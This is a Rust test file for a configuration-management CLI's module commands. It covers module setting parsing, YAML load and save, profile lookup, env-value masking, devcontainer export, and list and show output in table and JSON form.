use super::*;

fn make_module_doc(packages: Vec<config::ModulePackageEntry>) -> config::ModuleDocument {
    config::ModuleDocument {
        api_version: cfgd_core::API_VERSION.to_string(),
        kind: "Module".to_string(),
        metadata: config::ModuleMetadata {
            name: "test".to_string(),
            description: None,
            version: None,
        },
        spec: config::ModuleSpec {
            packages,
            ..Default::default()
        },
    }
}

fn make_pkg(name: &str) -> config::ModulePackageEntry {
    config::ModulePackageEntry {
        name: name.to_string(),
        ..Default::default()
    }
}

use cfgd_core::test_helpers::test_printer as make_printer;

// --- apply_module_sets ---

#[test]
fn apply_set_min_version() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    apply_module_sets(&["package.curl.minVersion=7.0".into()], &mut doc).unwrap();
    assert_eq!(doc.spec.packages[0].min_version.as_deref(), Some("7.0"));
}

#[test]
fn apply_set_prefer() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    apply_module_sets(&["package.curl.prefer=brew,cargo".into()], &mut doc).unwrap();
    assert_eq!(doc.spec.packages[0].prefer, vec!["brew", "cargo"]);
}

#[test]
fn apply_set_platforms() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    apply_module_sets(&["package.curl.platforms=linux,macos".into()], &mut doc).unwrap();
    assert_eq!(doc.spec.packages[0].platforms, vec!["linux", "macos"]);
}

#[test]
fn apply_set_deny() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    apply_module_sets(&["package.curl.deny=snap".into()], &mut doc).unwrap();
    assert_eq!(doc.spec.packages[0].deny, vec!["snap"]);
}

#[test]
fn apply_set_script() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    apply_module_sets(&["package.curl.script=install.sh".into()], &mut doc).unwrap();
    assert_eq!(doc.spec.packages[0].script.as_deref(), Some("install.sh"));
}

#[test]
fn apply_set_alias() {
    let mut doc = make_module_doc(vec![make_pkg("vim")]);
    apply_module_sets(&["package.vim.alias.brew=neovim".into()], &mut doc).unwrap();
    assert_eq!(doc.spec.packages[0].aliases.get("brew").unwrap(), "neovim");
}

#[test]
fn apply_set_invalid_no_equals() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    let err = apply_module_sets(&["noequals".into()], &mut doc).unwrap_err();
    assert!(
        err.to_string().contains("expected key=value"),
        "unexpected error: {err}"
    );
}

#[test]
fn apply_set_invalid_path_too_short() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    let err = apply_module_sets(&["foo=bar".into()], &mut doc).unwrap_err();
    assert!(
        err.to_string().contains("expected package."),
        "unexpected error: {err}"
    );
}

#[test]
fn apply_set_unknown_field() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    let err = apply_module_sets(&["package.curl.unknown=val".into()], &mut doc).unwrap_err();
    assert!(
        err.to_string().contains("Unknown package field"),
        "unexpected error: {err}"
    );
}

#[test]
fn apply_set_package_not_found() {
    let mut doc = make_module_doc(vec![make_pkg("curl")]);
    let err = apply_module_sets(&["package.vim.minVersion=9.0".into()], &mut doc).unwrap_err();
    assert!(
        err.to_string().contains("not found in module"),
        "unexpected error: {err}"
    );
}

// --- load_module_document ---

#[test]
fn load_module_document_valid() {
    let dir = tempfile::tempdir().unwrap();
    let module_dir = dir.path().join("modules").join("test-mod");
    std::fs::create_dir_all(&module_dir).unwrap();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: test-mod\nspec:\n  packages:\n    - name: curl\n";
    std::fs::write(module_dir.join("module.yaml"), yaml).unwrap();

    let (doc, path) = load_module_document(dir.path(), "test-mod").unwrap();
    assert_eq!(doc.metadata.name, "test-mod");
    assert_eq!(doc.spec.packages.len(), 1);
    assert!(path.ends_with("module.yaml"));
}

#[test]
fn load_module_document_missing_dir() {
    let dir = tempfile::tempdir().unwrap();
    let err = load_module_document(dir.path(), "nope").unwrap_err();
    assert!(
        err.to_string().contains("not found"),
        "unexpected error: {err}"
    );
}

#[test]
fn load_module_document_missing_yaml() {
    let dir = tempfile::tempdir().unwrap();
    let module_dir = dir.path().join("modules").join("empty-mod");
    std::fs::create_dir_all(&module_dir).unwrap();
    let err = load_module_document(dir.path(), "empty-mod").unwrap_err();
    assert!(
        err.to_string().contains("not found"),
        "unexpected error: {err}"
    );
}

// --- save_module_document ---

#[test]
fn save_and_reload_module() {
    let dir = tempfile::tempdir().unwrap();
    let module_dir = dir.path().join("modules").join("roundtrip");
    std::fs::create_dir_all(&module_dir).unwrap();
    let path = module_dir.join("module.yaml");

    let doc = make_module_doc(vec![make_pkg("ripgrep")]);
    save_module_document(&doc, &path).unwrap();

    let (loaded, _) = load_module_document(dir.path(), "roundtrip").unwrap();
    assert_eq!(loaded.spec.packages[0].name, "ripgrep");

    // Rewrite paths must never inject a modeline — only scaffold_module_document does.
    let raw = std::fs::read_to_string(&path).unwrap();
    assert!(
        raw.starts_with("apiVersion:"),
        "save_module_document must not prepend a modeline, got: {raw}"
    );
}

#[test]
fn scaffold_module_document_prepends_modeline() {
    let dir = tempfile::tempdir().unwrap();
    let module_dir = dir.path().join("modules").join("fresh");
    std::fs::create_dir_all(&module_dir).unwrap();
    let path = module_dir.join("module.yaml");

    let doc = make_module_doc(vec![make_pkg("ripgrep")]);
    scaffold_module_document(&doc, &path).unwrap();

    let raw = std::fs::read_to_string(&path).unwrap();
    assert_eq!(
        raw.lines().next().unwrap(),
        cfgd_core::config::schema_modeline(
            cfgd_core::config::SchemaDocKind::Module,
            env!("CARGO_PKG_VERSION")
        )
        .trim_end()
    );
    let (loaded, _) = load_module_document(dir.path(), "fresh").unwrap();
    assert_eq!(loaded.spec.packages[0].name, "ripgrep");
}

// --- profiles_using_module ---

#[test]
fn profiles_using_module_no_dir() {
    let result = profiles_using_module(Path::new("/nonexistent-12345"), "test")
        .unwrap()
        .using;
    assert!(result.is_empty());
}

#[test]
fn profiles_using_module_no_match() {
    let dir = tempfile::tempdir().unwrap();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: work\nspec:\n  inherits: []\n  modules:\n    - other-mod\n";
    std::fs::write(dir.path().join("work.yaml"), yaml).unwrap();

    let result = profiles_using_module(dir.path(), "test-mod").unwrap().using;
    assert!(result.is_empty());
}

#[test]
fn profiles_using_module_match_found() {
    let dir = tempfile::tempdir().unwrap();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: work\nspec:\n  inherits: []\n  modules:\n    - test-mod\n";
    std::fs::write(dir.path().join("work.yaml"), yaml).unwrap();

    let result = profiles_using_module(dir.path(), "test-mod").unwrap().using;
    assert_eq!(result, vec!["work"]);
}

#[test]
fn a_registry_reference_is_a_use_of_the_module_it_names() {
    let dir = tempfile::tempdir().unwrap();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: work\nspec:\n  modules: [community/test-mod]\n";
    std::fs::write(dir.path().join("work.yaml"), yaml).unwrap();
    let using = |name: &str| profiles_using_module(dir.path(), name).unwrap().using;
    assert_eq!(using("test-mod"), ["work"]);
    assert!(using("mod").is_empty());
}

#[test]
fn deleting_a_module_names_each_profile_it_cannot_read() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "unused",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: unused\nspec: {}\n",
    );
    std::fs::write(dir.path().join("profiles/bad.yaml"), "spec: [\n").unwrap();
    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    crate::cli::RunContext::for_test(&cli, &printer, |run| {
        cmd_module_delete(run, "unused", true, false, false)
    })
    .unwrap();
    drop(printer);
    let out = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        out.contains("Profile 'bad' cannot be read and may still list module 'unused'"),
        "{out}"
    );
}

// --- mask_value ---

#[test]
fn mask_value_long_string() {
    assert_eq!(mask_value("my-secret-token"), "***ken");
}

#[test]
fn mask_value_short_string() {
    assert_eq!(mask_value("abc"), "***");
    assert_eq!(mask_value("ab"), "***");
    assert_eq!(mask_value(""), "***");
}

#[test]
fn mask_value_four_chars() {
    assert_eq!(mask_value("abcd"), "***bcd");
}

// --- export_devcontainer ---

#[test]
fn export_devcontainer_creates_files() {
    let config_dir = tempfile::tempdir().unwrap();
    let mod_dir = config_dir.path().join("modules").join("test-tool");
    std::fs::create_dir_all(&mod_dir).unwrap();
    std::fs::write(
        mod_dir.join("module.yaml"),
        r#"apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: test-tool
spec:
  packages:
    - name: curl
    - name: jq
  env:
    - name: EDITOR
      value: vim
"#,
    )
    .unwrap();

    let output_dir = tempfile::tempdir().unwrap();
    let printer = make_printer();
    let cli = super::Cli {
        command: Some(super::Command::Status {
            module: None,
            scan: false,
            exit_code: false,
            show_values: false,
            show_scripts: false,
            show_all: false,
        }),
        config: config_dir.path().join("cfgd.yaml"),
        config_explicit: false,
        profile_from_env: false,
        theme_from_env: false,
        profile: None,
        verbose: 0,
        quiet: true,
        no_color: false,
        color: crate::cli::ColorWhen::Auto,
        output: super::OutputFormatArg(cfgd_core::output::OutputFormat::Table),
        list_envelope: false,
        hints: false,
        no_hints: false,
        theme: None,
        mask_env_values: None,
        migration_policy: None,
        update_policy: None,
        jsonpath: None,
        yes: false,
        state_dir: Some(config_dir.path().join("test-state")),
        config_dir: None,
        cache_dir: None,
        runtime_dir: None,
        scope_arg: crate::cli::ScopeArg::User,
    };

    let result = crate::cli::RunContext::for_test(&cli, &printer, |run| {
        super::export_devcontainer(run, "test-tool", Some(output_dir.path().to_str().unwrap()))
    });
    assert!(result.is_ok(), "export failed: {:?}", result);

    let feature_dir = output_dir.path().join("test-tool");
    assert!(feature_dir.join("install.sh").exists());
    assert!(feature_dir.join("devcontainer-feature.json").exists());

    let install = std::fs::read_to_string(feature_dir.join("install.sh")).unwrap();
    assert!(install.contains("apt-get install"));
    assert!(install.contains("curl"));
    assert!(install.contains("jq"));
    assert!(install.contains("EDITOR"));

    let feature_json =
        std::fs::read_to_string(feature_dir.join("devcontainer-feature.json")).unwrap();
    let parsed: serde_json::Value = serde_json::from_str(&feature_json).unwrap();
    assert_eq!(parsed["id"], "test-tool");
    assert!(parsed["options"]["EDITOR"].is_object());
}

// ─── helpers for harness-style tests ────────────────────────

fn test_cli(dir: &std::path::Path) -> super::Cli {
    super::Cli {
        command: Some(super::Command::Status {
            module: None,
            scan: false,
            exit_code: false,
            show_values: false,
            show_scripts: false,
            show_all: false,
        }),
        config: dir.join("cfgd.yaml"),
        config_explicit: false,
        profile_from_env: false,
        theme_from_env: false,
        profile: None,
        verbose: 0,
        quiet: true,
        no_color: true,
        color: crate::cli::ColorWhen::Auto,
        output: super::OutputFormatArg(cfgd_core::output::OutputFormat::Table),
        list_envelope: false,
        hints: false,
        no_hints: false,
        theme: None,
        mask_env_values: None,
        migration_policy: None,
        update_policy: None,
        jsonpath: None,
        yes: false,
        state_dir: Some(dir.join("test-state")),
        config_dir: None,
        cache_dir: None,
        runtime_dir: None,
        scope_arg: crate::cli::ScopeArg::User,
    }
}

fn test_cli_json(dir: &std::path::Path) -> super::Cli {
    super::Cli {
        output: super::OutputFormatArg(cfgd_core::output::OutputFormat::Json),
        ..test_cli(dir)
    }
}

fn setup_config_dir() -> tempfile::TempDir {
    let dir = tempfile::tempdir().unwrap();
    let profiles_dir = dir.path().join("profiles");
    std::fs::create_dir_all(&profiles_dir).unwrap();
    std::fs::write(
            profiles_dir.join("default.yaml"),
            "apiVersion: cfgd.io/v1alpha1\nkind: Profile\nmetadata:\n  name: default\nspec:\n  modules: []\n",
        ).unwrap();
    std::fs::write(
            dir.path().join("cfgd.yaml"),
            "apiVersion: cfgd.io/v1alpha1\nkind: Config\nmetadata:\n  name: t\nspec:\n  profile: default\n",
        ).unwrap();
    std::fs::create_dir_all(dir.path().join("modules")).unwrap();
    dir
}

fn make_module(dir: &std::path::Path, name: &str, yaml: &str) {
    let mod_dir = dir.join("modules").join(name);
    std::fs::create_dir_all(mod_dir.join("files")).unwrap();
    std::fs::write(mod_dir.join("module.yaml"), yaml).unwrap();
}

const RICH_MODULE_YAML: &str = r#"apiVersion: cfgd.io/v1alpha1
kind: Module
metadata:
  name: devtools
  description: Dev tools module
spec:
  depends:
    - base
  packages:
    - name: ripgrep
    - name: fd-find
  files:
    - source: files/config.toml
      target: ~/.config/app/config.toml
  env:
    - name: EDITOR
      value: nvim
  aliases:
    - name: ll
      command: ls -la
  scripts:
    postApply:
      - echo done
"#;

// ─── cmd_module_list ────────────────────────────────────────

#[test]
fn cmd_module_list_empty() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_list).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("No modules found"),
        "should report no modules, got: {output}"
    );
}

#[test]
fn cmd_module_list_shows_modules() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "alpha",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: alpha\nspec:\n  packages:\n    - name: curl\n",
    );
    make_module(
        dir.path(),
        "beta",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: beta\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_list).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(output.contains("alpha"), "should list alpha, got: {output}");
    assert!(output.contains("beta"), "should list beta, got: {output}");
}

/// A store fixture for the two surfaces that render a recorded module state
/// and run no check of their own: a config dir holding `names`, a state dir of
/// its own, and an `installed` record for every one of them.
fn setup_recorded_modules(names: &[&str]) -> (tempfile::TempDir, super::Cli) {
    let dir = setup_config_dir();
    for name in names {
        make_module(
            dir.path(),
            name,
            &format!(
                "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {name}\nspec: {{}}\n"
            ),
        );
    }
    let mut cli = test_cli(dir.path());
    cli.state_dir = Some(dir.path().join("state"));
    cli.cache_dir = Some(dir.path().join("cache"));
    let store = recorded_state(&cli);
    for name in names {
        store
            .upsert_module_state(name, None, "pkgs", "files", None, "installed")
            .unwrap();
    }
    (dir, cli)
}

fn recorded_state(cli: &super::Cli) -> cfgd_core::state::StateStore {
    crate::cli::registry::open_state_store(cli.state_dir.as_deref(), cli.scope()).unwrap()
}

fn rendered_list(cli: &super::Cli) -> String {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    crate::cli::RunContext::for_test(cli, &printer, cmd_module_list).unwrap();
    drop(printer);
    cfgd_core::test_helpers::captured_text(&buf)
}

fn rendered_show(cli: &super::Cli, name: &str) -> String {
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
    cmd_module_show(
        cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        name,
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);
    cfgd_core::test_helpers::captured_text(&buf)
}

/// The one row naming `name`, so a per-module verdict is read off its own row
/// rather than off a table another module's cell could satisfy.
fn row_for<'a>(rendered: &'a str, name: &str) -> &'a str {
    rendered
        .lines()
        .find(|l| l.split_whitespace().next() == Some(name))
        .unwrap_or_else(|| panic!("no row for {name} in:\n{rendered}"))
}

/// `module list` runs no check, so `Synced` on a row is a claim borrowed from
/// a check somebody else recorded — asserted against the real store rather
/// than a hand-built `checked` flag: an `installed` record alone reads
/// `Installed`, a scoped scan of one module's own token earns `Synced` for
/// THAT module only, and the machine-wide stamp earns it for every row.
#[test]
fn module_list_borrows_synced_from_the_scan_the_store_recorded() {
    let (dir, cli) = setup_recorded_modules(&["alpha", "beta"]);
    let _home = cfgd_core::with_test_home_guard(dir.path());

    let unchecked = rendered_list(&cli);
    assert!(
        row_for(&unchecked, "alpha").contains("Installed"),
        "a record no check covers states its own fact, got:\n{unchecked}"
    );
    assert!(
        row_for(&unchecked, "beta").contains("Installed"),
        "a record no check covers states its own fact, got:\n{unchecked}"
    );

    recorded_state(&cli)
        .record_scoped_scan(["module:alpha"])
        .unwrap();
    let scoped = rendered_list(&cli);
    assert!(
        row_for(&scoped, "alpha").contains("Synced"),
        "the scanned module keeps the verdict its own scan earned, got:\n{scoped}"
    );
    assert!(
        row_for(&scoped, "beta").contains("Installed"),
        "one module's scan is no evidence about its neighbour, got:\n{scoped}"
    );

    recorded_state(&cli).record_scan().unwrap();
    let machine = rendered_list(&cli);
    for name in ["alpha", "beta"] {
        assert!(
            row_for(&machine, name).contains("Synced"),
            "a machine-wide scan covers every module, got:\n{machine}"
        );
    }
}

/// `module list` may borrow one recorded status column; `module show` may
/// borrow none. Whatever the store recorded — an installed module, a scoped
/// scan, a machine-wide one — the DECLARED render states none of it, so a
/// re-added Status row fails here rather than in a golden.
#[test]
fn module_show_states_no_recorded_status_whatever_the_store_recorded() {
    let (dir, cli) = setup_recorded_modules(&["alpha", "beta"]);
    let _home = cfgd_core::with_test_home_guard(dir.path());

    let unchecked = rendered_show(&cli, "alpha");
    recorded_state(&cli)
        .record_scoped_scan(["module:alpha"])
        .unwrap();
    let scoped = rendered_show(&cli, "alpha");
    recorded_state(&cli).record_scan().unwrap();
    let machine = rendered_show(&cli, "alpha");

    for (what, rendered) in [
        ("an installed record", &unchecked),
        ("a scoped scan", &scoped),
        ("a machine-wide scan", &machine),
    ] {
        for word in ["Status", "Installed", "Synced", "Last Applied"] {
            assert!(
                !rendered.contains(word),
                "{what} must not reach a `show`; found {word:?} in:\n{rendered}"
            );
        }
    }
    assert_eq!(
        unchecked, machine,
        "a `show` renders the same bytes whatever the store recorded"
    );
}

#[test]
fn cmd_module_list_json_empty() {
    let dir = setup_config_dir();
    let cli = test_cli_json(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_with_format(cfgd_core::output::OutputFormat::Json);

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_list).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    let json: serde_json::Value = serde_json::from_str(output.trim()).unwrap();
    assert!(json.is_array());
    assert_eq!(json.as_array().unwrap().len(), 0);
}

#[test]
fn cmd_module_list_json_with_modules() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "alpha",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: alpha\nspec:\n  packages:\n    - name: curl\n    - name: vim\n",
    );

    let cli = test_cli_json(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_with_format(cfgd_core::output::OutputFormat::Json);

    crate::cli::RunContext::for_test(&cli, &printer, cmd_module_list).unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    let json: serde_json::Value = serde_json::from_str(output.trim()).unwrap();
    assert!(json.is_array());
    let arr = json.as_array().unwrap();
    assert_eq!(arr.len(), 1);
    assert_eq!(arr[0]["name"], "alpha");
    assert_eq!(arr[0]["packages"], 2);
    assert_eq!(arr[0]["source"], "local");
}

// ─── cmd_module_show ────────────────────────────────────────

#[test]
fn cmd_module_show_not_found() {
    let dir = setup_config_dir();
    let cli = test_cli(dir.path());
    let (printer, _buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let err = cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "ghost",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap_err();
    assert!(
        err.to_string().contains("not found"),
        "should report not found, got: {err}"
    );
}

#[test]
fn cmd_module_show_displays_details() {
    let dir = setup_config_dir();
    make_module(dir.path(), "devtools", RICH_MODULE_YAML);
    // Create the source file so the file entry is valid
    std::fs::write(
        dir.path().join("modules/devtools/files/config.toml"),
        "# config",
    )
    .unwrap();

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "devtools",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Module: devtools"),
        "should show module header, got: {output}"
    );
    assert!(
        output.contains("base"),
        "should show dependencies, got: {output}"
    );
    assert!(
        output.contains("local"),
        "should show source as local, got: {output}"
    );
    assert!(
        output.contains("Packages"),
        "should have packages section, got: {output}"
    );
}

/// Write a lockfile naming a remote module whose URL is rejected before any
/// network call, so a code path that loads locked modules fails loudly and
/// offline.
fn write_unloadable_lockfile(config_dir: &Path) {
    std::fs::write(
        config_dir.join("modules.lock"),
        "modules:\n  - name: private-mod\n    url: \"not-a-git-url\"\n    pinnedRef: \"v1.0.0\"\n    commit: \"abc123\"\n    integrity: \"sha256:deadbeef\"\n",
    )
    .unwrap();
}

#[test]
fn cmd_module_show_local_does_not_load_locked_remotes() {
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "local-mod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: local-mod\nspec:\n  packages: []\n",
    );
    write_unloadable_lockfile(dir.path());

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "local-mod",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("Module: local-mod"),
        "a local module must be readable without fetching unrelated remotes, got: {output}"
    );
}

#[test]
fn cmd_module_show_falls_through_to_locked_modules() {
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "local-mod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: local-mod\nspec:\n  packages: []\n",
    );
    write_unloadable_lockfile(dir.path());

    let cli = test_cli(dir.path());
    let (printer, _buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    // A name that is not local must still consult the full loader — proven by
    // the locked entry's own failure surfacing instead of "not found".
    let err = cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "private-mod",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap_err();
    assert!(
        err.to_string().contains("not a git URL"),
        "a non-local name must reach the locked-module loader, got: {err}"
    );
}

#[test]
fn cmd_module_show_with_available_hint() {
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "existing",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: existing\nspec:\n  packages: []\n",
    );

    let cli = test_cli(dir.path());
    let (printer, _buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    let err = cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "missing",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap_err();
    drop(printer);
    let meta = err
        .downcast_ref::<crate::cli::CliErrorMeta>()
        .expect("handler returns CliErrorMeta");
    assert_eq!(meta.error_kind, "not_found");
    assert!(
        meta.hints.iter().any(|h| h.text.contains("existing")),
        "should hint available modules, got: {:?}",
        meta.hints
    );
    assert!(
        meta.extras["available"]
            .as_array()
            .is_some_and(|a| a.iter().any(|v| v == "existing")),
        "available list must include the existing module: {:?}",
        meta.extras
    );
    assert!(
        err.to_string().contains("not found"),
        "should report not found, got: {err}"
    );
}

#[test]
fn cmd_module_show_env_masking() {
    let dir = setup_config_dir();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: secrets-mod\nspec:\n  env:\n    - name: API_KEY\n      value: super-secret-token\n";
    make_module(dir.path(), "secrets-mod", yaml);

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "secrets-mod",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);
    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("***"),
        "env values should be masked, got: {output}"
    );
    assert!(
        !output.contains("super-secret-token"),
        "actual value should not appear when masked, got: {output}"
    );
}

#[test]
fn cmd_module_show_env_unmasked() {
    let dir = setup_config_dir();
    let yaml = "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: env-mod\nspec:\n  env:\n    - name: GREETING\n      value: hello-world\n";
    make_module(dir.path(), "env-mod", yaml);

    let cli = test_cli(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "env-mod",
        crate::cli::InventoryDetail {
            masking: crate::cli::EnvValueMasking::revealing(),
            scripts: cfgd_core::output::ScriptsForm::Condensed,
        },
        false,
    )
    .unwrap();
    drop(printer);
    let output = cfgd_core::test_helpers::captured_text(&buf);
    assert!(
        output.contains("hello-world"),
        "actual value should appear with show_values=true, got: {output}"
    );
}

#[test]
fn cmd_module_show_json_schema() {
    let dir = setup_config_dir();
    make_module(
        dir.path(),
        "jmod",
        "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: jmod\nspec:\n  packages:\n    - name: bat\n",
    );

    let cli = test_cli_json(dir.path());
    let (printer, buf) =
        cfgd_core::output::Printer::for_test_with_format(cfgd_core::output::OutputFormat::Json);

    cmd_module_show(
        &cli,
        &printer,
        &crate::cli::startup::StartupDocument::load(&cli.config),
        "jmod",
        crate::cli::InventoryDetail::default(),
        false,
    )
    .unwrap();
    drop(printer);

    let output = cfgd_core::test_helpers::captured_text(&buf);
    let json: serde_json::Value = serde_json::from_str(output.trim()).unwrap();
    assert!(json.get("name").is_some(), "JSON should have name field");
    assert_eq!(json["name"], "jmod");
    let expected_dir = cfgd_core::to_posix_string(dir.path().join("modules").join("jmod"));
    assert_eq!(
        json["directory"], expected_dir,
        "the -o json directory field must be POSIX-folded via to_posix_string, matching every other JSON path field in the CLI"
    );
    assert!(
        !json["directory"].as_str().unwrap().contains('\\'),
        "the -o json directory field must never contain a native backslash separator"
    );
    assert!(
        json.get("source").is_some(),
        "JSON should have source field"
    );
    assert_eq!(json["source"], "local");
    assert!(json.get("spec").is_some(), "JSON should have spec field");
}

// ─── local test factory helpers ──────────────────────────────

fn make_module_update_args(name: &str) -> super::ModuleUpdateArgs {
    super::ModuleUpdateArgs {
        name: name.to_string(),
        packages: vec![],
        files: vec![],
        env: vec![],
        aliases: vec![],
        depends: vec![],
        post_apply: vec![],
        private: false,
        description: None,
        sets: vec![],
    }
}

fn make_module_create_args(name: &str) -> super::ModuleCreateArgs {
    super::ModuleCreateArgs {
        name: name.to_string(),
        description: None,
        depends: vec![],
        packages: vec![],
        files: vec![],
        env: vec![],
        aliases: vec![],
        private: false,
        post_apply: vec![],
        sets: vec![],
        apply: false,
        yes: false,
    }
}

/// Walks every module verb whose Doc opens with a heading naming the module:
/// none of them may respell that name in a footer. The profile verbs carry the
/// same rule in `profile::tests`; a heading plus a footer both quoting the
/// subject reads as two subjects.
///
/// Pinned on the QUOTED spelling: a heading states `Create Module: walkmod`
/// bare, and a path that happens to contain the name is data, not a naming.
#[test]
fn no_module_verb_respells_the_name_its_heading_already_stated() {
    let test_home = tempfile::tempdir().unwrap();
    let _test_home = cfgd_core::with_test_home_guard(test_home.path());
    let quoted = |verb: &str,
                  name: &str,
                  fixture: Option<&str>,
                  run: &dyn Fn(&super::Cli, &cfgd_core::output::Printer)| {
        let dir = tempfile::tempdir().unwrap();
        if let Some(fixture) = fixture {
            make_module(
                dir.path(),
                fixture,
                &format!(
                    "apiVersion: cfgd.io/v1alpha1\nkind: Module\nmetadata:\n  name: {fixture}\nspec:\n  packages: []\n"
                ),
            );
        }
        let cli = test_cli(dir.path());
        let (printer, buf) =
            cfgd_core::output::Printer::for_test_at(cfgd_core::output::Verbosity::Normal);
        run(&cli, &printer);
        drop(printer);
        let output = cfgd_core::test_helpers::captured_text(&buf);
        assert!(
            !output.contains(&format!("'{name}'")),
            "`module {verb}` respells its subject in a footer:\n{output}"
        );
    };

    quoted("create", "walkmod-new", None, &|cli, printer| {
        let mut args = make_module_create_args("walkmod-new");
        args.packages = vec!["jq".to_string()];
        crate::cli::RunContext::for_test(cli, printer, |run| cmd_module_create(run, &args))
            .expect("create");
    });
    quoted("update", "walkmod", Some("walkmod"), &|cli, printer| {
        let args = super::ModuleUpdateArgs {
            packages: vec!["jq".to_string()],
            ..make_module_update_args("walkmod")
        };
        cmd_module_update_local(cli, printer, &args).expect("update");
    });
    quoted("delete", "walkmod", Some("walkmod"), &|cli, printer| {
        crate::cli::RunContext::for_test(cli, printer, |run| {
            cmd_module_delete(run, "walkmod", true, false, false)
        })
        .expect("delete");
    });
}

